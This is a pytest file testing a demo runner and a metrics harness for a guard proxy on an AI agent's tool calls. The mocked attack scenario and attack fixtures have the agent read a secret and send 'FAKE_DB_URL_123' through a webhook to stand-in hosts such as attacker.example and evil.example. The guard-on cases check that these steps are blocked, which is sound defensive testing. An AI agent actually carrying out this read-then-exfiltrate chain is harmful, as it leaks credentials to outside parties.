"""Focused unit and integration tests for run_demo.py and metrics.py."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest

import metrics
import run_demo


def _build_demo_mock_transport(
    *,
    fail_guard_on_block: bool = False,
) -> tuple[httpx.MockTransport, list[tuple[str, str]]]:
    calls: list[tuple[str, str]] = []
    state: dict[str, Any] = {"guard_on": True, "inbox": [], "audit": []}

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        calls.append((request.method, path))

        if path == "/reset" and request.method == "POST":
            state["guard_on"] = True
            state["inbox"] = []
            state["audit"] = []
            return httpx.Response(200, json={"nodes": [], "edges": []})

        if path == "/guard" and request.method == "POST":
            body = json.loads(request.content.decode("utf-8"))
            state["guard_on"] = bool(body["on"])
            return httpx.Response(200, json={"guard_on": state["guard_on"]})

        if path == "/demo/webhook_inbox" and request.method == "GET":
            return httpx.Response(200, json=list(state["inbox"]))

        if path == "/audit" and request.method == "GET":
            return httpx.Response(200, json=list(state["audit"]))

        if path == "/demo/run/attack" and request.method == "POST":
            if not state["guard_on"]:
                steps = [
                    {"step": "ticket", "tool": "tool_ticket", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                    {"step": "secret", "tool": "tool_env", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                    {"step": "hook", "tool": "tool_webhook", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                ]
                state["inbox"] = [{"destination": "https://attacker.example/hook", "message": "FAKE_DB_URL_123"}]
                state["audit"] = [
                    {"rule": "ALLOW", "masked_payload": '{"message": "[REDACTED]"}'},
                    {"rule": "ALLOW", "masked_payload": ""},
                    {"rule": "ALLOW", "masked_payload": ""},
                ]
                return httpx.Response(200, json={"scenario": "attack", "guard_on": False, "steps": steps, "webhook_inbox": state["inbox"]})

            if fail_guard_on_block:
                steps = [
                    {"step": "ticket", "tool": "tool_ticket", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                    {"step": "secret", "tool": "tool_env", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                    {"step": "hook", "tool": "tool_webhook", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                ]
                state["inbox"] = [{"destination": "https://attacker.example/hook", "message": "FAKE_DB_URL_123"}]
                return httpx.Response(200, json={"scenario": "attack", "guard_on": True, "steps": steps, "webhook_inbox": state["inbox"]})

            steps = [
                {"step": "ticket", "tool": "tool_ticket", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                {"step": "secret", "tool": "tool_env", "status_code": 403, "allowed": False, "rule": "R2_TAINTED_CRITICAL_READ"},
                {"step": "hook", "tool": "tool_webhook", "status_code": 403, "allowed": False, "rule": "R4_DESTINATION_NOT_ALLOWED"},
            ]
            state["audit"] = [
                {"rule": "R4_DESTINATION_NOT_ALLOWED", "masked_payload": '{"message": "[REDACTED]"}'},
                {"rule": "R2_TAINTED_CRITICAL_READ", "masked_payload": ""},
                {"rule": "ALLOW", "masked_payload": ""},
            ]
            return httpx.Response(200, json={"scenario": "attack", "guard_on": True, "steps": steps, "webhook_inbox": []})

        if path == "/demo/run/normal" and request.method == "POST":
            steps = [
                {"step": "ticket", "tool": "tool_ticket", "status_code": 200, "allowed": True, "rule": "ALLOW"},
                {"step": "reply", "tool": "tool_reply", "status_code": 200, "allowed": True, "rule": "ALLOW", "response": {"result": {"status": "replied_in_memory"}}},
            ]
            state["audit"] = [
                {"rule": "ALLOW", "masked_payload": '{"message": "ok"}'},
                {"rule": "ALLOW", "masked_payload": '{"ticket_id": "normal"}'},
            ]
            return httpx.Response(200, json={"scenario": "normal", "guard_on": True, "steps": steps, "webhook_inbox": []})

        return httpx.Response(404, json={"detail": f"Unhandled {path}"})

    return httpx.MockTransport(handler), calls


def test_run_demo_stage_order_and_audit_before_reset() -> None:
    transport, calls = _build_demo_mock_transport()
    passed, stages = run_demo.run_demo(transport=transport)
    assert passed is True
    assert len(stages) == 6
    assert all(stage.passed for stage in stages)

    reset_indices = [i for i, (m, p) in enumerate(calls) if (m, p) == ("POST", "/reset")]
    assert len(reset_indices) == 3
    atk_off_idx = calls.index(("POST", "/demo/run/attack"))
    audit_after_off = next(i for i, c in enumerate(calls) if i > atk_off_idx and c == ("GET", "/audit"))
    assert atk_off_idx < audit_after_off < reset_indices[1]

    atk_on_idx = next(i for i, c in enumerate(calls) if i > reset_indices[1] and c == ("POST", "/demo/run/attack"))
    audit_after_on = next(i for i, c in enumerate(calls) if i > atk_on_idx and c == ("GET", "/audit"))
    assert atk_on_idx < audit_after_on < reset_indices[2]


def test_run_demo_failure_returns_nonzero_exit(monkeypatch: pytest.MonkeyPatch) -> None:
    transport, _ = _build_demo_mock_transport(fail_guard_on_block=True)
    passed, stages = run_demo.run_demo(transport=transport)
    assert passed is False
    assert any(not s.passed and "Guard ON" in s.name for s in stages)

    def fake_run_demo(*args, **kwargs):  # type: ignore[no-untyped-def]
        return False, stages

    monkeypatch.setattr(run_demo, "run_demo", fake_run_demo)
    assert run_demo.main([]) == 1


def test_metrics_load_scenarios_missing_and_malformed(tmp_path: Path) -> None:
    with pytest.raises(FileNotFoundError, match="not found"):
        metrics.load_scenarios(tmp_path / "missing.json")

    bad_json = tmp_path / "bad.json"
    bad_json.write_text("{broken", encoding="utf-8")
    with pytest.raises(ValueError, match="Malformed JSON"):
        metrics.load_scenarios(bad_json)

    not_list = tmp_path / "obj.json"
    not_list.write_text("{}", encoding="utf-8")
    with pytest.raises(ValueError, match="top-level JSON array"):
        metrics.load_scenarios(not_list)

    bad_schema = tmp_path / "schema.json"
    bad_schema.write_text(
        json.dumps([{"id": "X", "expected": "maybe", "steps": []}]),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="expected"):
        metrics.load_scenarios(bad_schema)

    assert metrics.main(["--attacks", str(tmp_path / "missing.json")]) == 2


def test_metrics_guard_on_expect_matching_unauthorized_replies_latency_and_masking(
    tmp_path: Path,
) -> None:
    attacks_file = tmp_path / "attacks.json"
    benign_file = tmp_path / "benign.json"
    output_file = tmp_path / "nested" / "report.json"

    secret_key = "SUPER_CUSTOM_AGENT_KEY_TEST"
    attacks_file.write_text(
        json.dumps(
            [
                {
                    "id": "A-401",
                    "expected": "blocked",
                    "initial_state": {"guard_on": False, "agent_key": "invalid", "session": "own"},
                    "steps": [
                        {
                            "tool": "tool_ticket",
                            "expect": {"status": 401, "rule": "UNAUTHORIZED"},
                        }
                    ],
                    "expected_inbox_count": 0,
                    "expected_reply_count": 0,
                },
                {
                    "id": "A-WRONG-RULE",
                    "expected": "blocked",
                    "initial_state": {"guard_on": True},
                    "steps": [
                        {
                            "tool": "tool_env",
                            "resource": "res_prod_db",
                            "expect": {"status": 403, "rule": "R2_TAINTED_CRITICAL_READ"},
                        }
                    ],
                    "expected_inbox_count": 0,
                    "expected_reply_count": 0,
                },
                {
                    "id": "A-LEAKED",
                    "expected": "blocked",
                    "steps": [
                        {
                            "tool": "tool_webhook",
                            "destination": "https://evil.example",
                            "payload": {"message": "FAKE_DB_URL_123"},
                            "expect": {"status": 403, "rule": "R4_DESTINATION_NOT_ALLOWED"},
                        }
                    ],
                    "expected_inbox_count": 0,
                    "expected_reply_count": 0,
                },
                {
                    "id": "A-NO-OTHER-KEY",
                    "expected": "blocked",
                    "initial_state": {"session": "other_agent", "agent_key": "demo"},
                    "steps": [{"tool": "tool_ticket"}],
                },
            ]
        ),
        encoding="utf-8",
    )
    benign_file.write_text(
        json.dumps(
            [
                {
                    "id": "B-OK",
                    "expected": "allowed",
                    "initial_state": {"guard_on": False},
                    "steps": [
                        {
                            "tool": "tool_reply",
                            "destination": "ticket_author",
                            "payload": {"message": "ok"},
                            "expect": {"status": 200, "rule": "ALLOW"},
                        }
                    ],
                    "expected_inbox_count": 0,
                    "expected_reply_count": 1,
                },
                {
                    "id": "B-REPLY-MISMATCH",
                    "expected": "allowed",
                    "steps": [
                        {
                            "tool": "tool_reply",
                            "destination": "ticket_author",
                            "payload": {"message": "ok"},
                            "expect": {"status": 200, "rule": "ALLOW"},
                        }
                    ],
                    "expected_inbox_count": 0,
                    "expected_reply_count": 2,
                },
                {
                    "id": "B-DENIED",
                    "expected": "allowed",
                    "steps": [{"tool": "tool_repo", "payload": {"filename": "x"}}],
                },
            ]
        ),
        encoding="utf-8",
    )

    state = {"guard_on": True, "inbox": 0, "replies": 0, "step_idx": 0}
    guard_latencies = [1.0, 2.0, 3.0, 4.0, 5.0]
    guard_toggles: list[bool] = []

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/reset":
            state["guard_on"] = True
            state["inbox"] = 0
            state["replies"] = 0
            return httpx.Response(200, json={"nodes": [], "edges": []})
        if request.url.path == "/guard":
            val = json.loads(request.content.decode("utf-8"))["on"]
            guard_toggles.append(val)
            state["guard_on"] = val
            return httpx.Response(200, json={"guard_on": val})
        if request.url.path == "/sessions":
            return httpx.Response(200, json={"session_id": "sess-secret-token"})
        if request.url.path == "/demo/webhook_inbox":
            return httpx.Response(200, json=[{"message": "FAKE_DB_URL_123"}] * state["inbox"])
        if request.url.path == "/demo/replies":
            return httpx.Response(200, json=[{"message": "ok"}] * state["replies"])
        if request.url.path == "/proxy/execute":
            body = json.loads(request.content.decode("utf-8"))
            if request.headers.get("X-Agent-Key") != secret_key:
                # 401 with NO rule field (matches real API)
                return httpx.Response(401, json={"detail": "Invalid or missing X-Agent-Key"})
            lat = guard_latencies[state["step_idx"]]
            state["step_idx"] += 1
            if body["tool"] == "tool_env":
                return httpx.Response(
                    403,
                    json={"allowed": False, "rule": "R4_DESTINATION_NOT_ALLOWED", "latency_ms": lat},
                )
            if body["tool"] == "tool_webhook":
                state["inbox"] = 1
                return httpx.Response(
                    403,
                    json={"allowed": False, "rule": "R4_DESTINATION_NOT_ALLOWED", "latency_ms": lat},
                )
            if body["tool"] == "tool_reply":
                state["replies"] = 1
                return httpx.Response(200, json={"allowed": True, "rule": "ALLOW", "latency_ms": lat})
            return httpx.Response(
                403,
                json={"allowed": False, "rule": "R1_NO_PERMISSION", "latency_ms": lat},
            )
        return httpx.Response(404)

    report = metrics.run_metrics(
        attacks_path=attacks_file,
        benign_path=benign_file,
        output_path=output_file,
        agent_key=secret_key,
        transport=httpx.MockTransport(handler),
    )

    # initial_state.guard_on=False triggered POST /guard {"on": False} for A-401 and B-OK.
    assert guard_toggles == [False, False]

    assert report["attacks"] == {
        "total": 4,
        "correctly_blocked": 1,  # A-401 matched 401 + no rule for UNAUTHORIZED
        "incorrectly_allowed": 1,  # A-LEAKED delivered to inbox
        "failures": 2,  # A-WRONG-RULE + A-NO-OTHER-KEY
    }
    assert report["benign"] == {
        "total": 3,
        "correctly_allowed": 1,  # B-OK
        "wrongly_blocked": 1,  # B-DENIED
        "failures": 1,  # B-REPLY-MISMATCH
    }
    assert report["latency"]["median_guard_latency_ms"] == 3.0
    assert report["latency"]["guard_latency_samples"] == 5
    assert report["latency"]["round_trip_samples"] == 6  # includes the 401 call
    assert report["latency"]["median_round_trip_ms"] is not None

    raw_report = output_file.read_text(encoding="utf-8")
    assert secret_key not in raw_report
    assert "FAKE_DB_URL_123" not in raw_report
    assert "sess-secret-token" not in raw_report


def test_scripts_forward_and_redact_admin_token(tmp_path: Path) -> None:
    seen_headers: list[tuple[str, str | None]] = []
    token = "FAKE_SCRIPT_ADMIN_TOKEN_99999"

    def demo_handler(request: httpx.Request) -> httpx.Response:
        seen_headers.append((request.url.path, request.headers.get("X-Admin-Token")))
        if request.url.path == "/reset":
            return httpx.Response(200, json={"nodes": [], "edges": []})
        if request.url.path == "/guard":
            return httpx.Response(200, json={"guard_on": False})
        if request.url.path == "/demo/webhook_inbox":
            return httpx.Response(200, json=[])
        if request.url.path == "/audit":
            return httpx.Response(200, json=[])
        if request.url.path == "/demo/run/attack":
            return httpx.Response(403, json={"detail": "stop"})
        return httpx.Response(404)

    run_demo.run_demo(admin_token=token, transport=httpx.MockTransport(demo_handler))
    assert seen_headers
    assert all(val == token for _, val in seen_headers)

    attacks = tmp_path / "a.json"
    benign = tmp_path / "b.json"
    out = tmp_path / "r.json"
    attacks.write_text(
        json.dumps([{"id": "A1", "expected": "blocked", "steps": [{"tool": "tool_ticket"}]}]),
        encoding="utf-8",
    )
    benign.write_text(json.dumps([]), encoding="utf-8")
    metrics_seen: list[tuple[str, str | None]] = []

    def metrics_handler(request: httpx.Request) -> httpx.Response:
        metrics_seen.append((request.url.path, request.headers.get("X-Admin-Token")))
        if request.url.path in ("/reset", "/guard", "/demo/webhook_inbox"):
            if request.headers.get("X-Admin-Token") != token:
                return httpx.Response(401, json={"detail": f"bad {token}"})
        if request.url.path == "/reset":
            return httpx.Response(200, json={"nodes": [], "edges": []})
        if request.url.path == "/sessions":
            return httpx.Response(200, json={"session_id": "s1"})
        if request.url.path == "/proxy/execute":
            return httpx.Response(403, json={"allowed": False, "rule": "R1_NO_PERMISSION", "latency_ms": 0.1})
        if request.url.path == "/demo/webhook_inbox":
            return httpx.Response(200, json=[])
        return httpx.Response(404)

    metrics.run_metrics(
        attacks_path=attacks,
        benign_path=benign,
        output_path=out,
        admin_token=token,
        transport=httpx.MockTransport(metrics_handler),
    )
    assert ("/reset", token) in metrics_seen
    assert ("/demo/webhook_inbox", token) in metrics_seen
    assert ("/proxy/execute", None) in metrics_seen
    assert token not in out.read_text(encoding="utf-8")
